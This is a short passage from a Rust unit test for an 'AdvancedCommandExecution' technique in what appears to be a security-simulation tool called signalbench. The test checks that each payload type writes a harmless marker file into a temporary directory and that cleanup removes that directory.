            ("encoded", "signalbench_test_env_exec.txt"),
            ("encoded", "signalbench_test_encoded_exec.txt"),
        ] {
            let temp = tempfile::tempdir().unwrap();
            let dir = temp.path().join("work");
            let c = config(&[
                ("payload_type", payload),
                ("output_dir", dir.to_str().unwrap()),
                ("log_file", temp.path().join("log").to_str().unwrap()),
            ]);
            let t = AdvancedCommandExecution {};
            let r = t.execute(&c, false).await.unwrap();
            assert!(dir.join(marker).exists(), "{payload}: {marker}");
            t.cleanup(&r.artifacts).await.unwrap();
            assert!(!dir.exists());
        }
    }
}
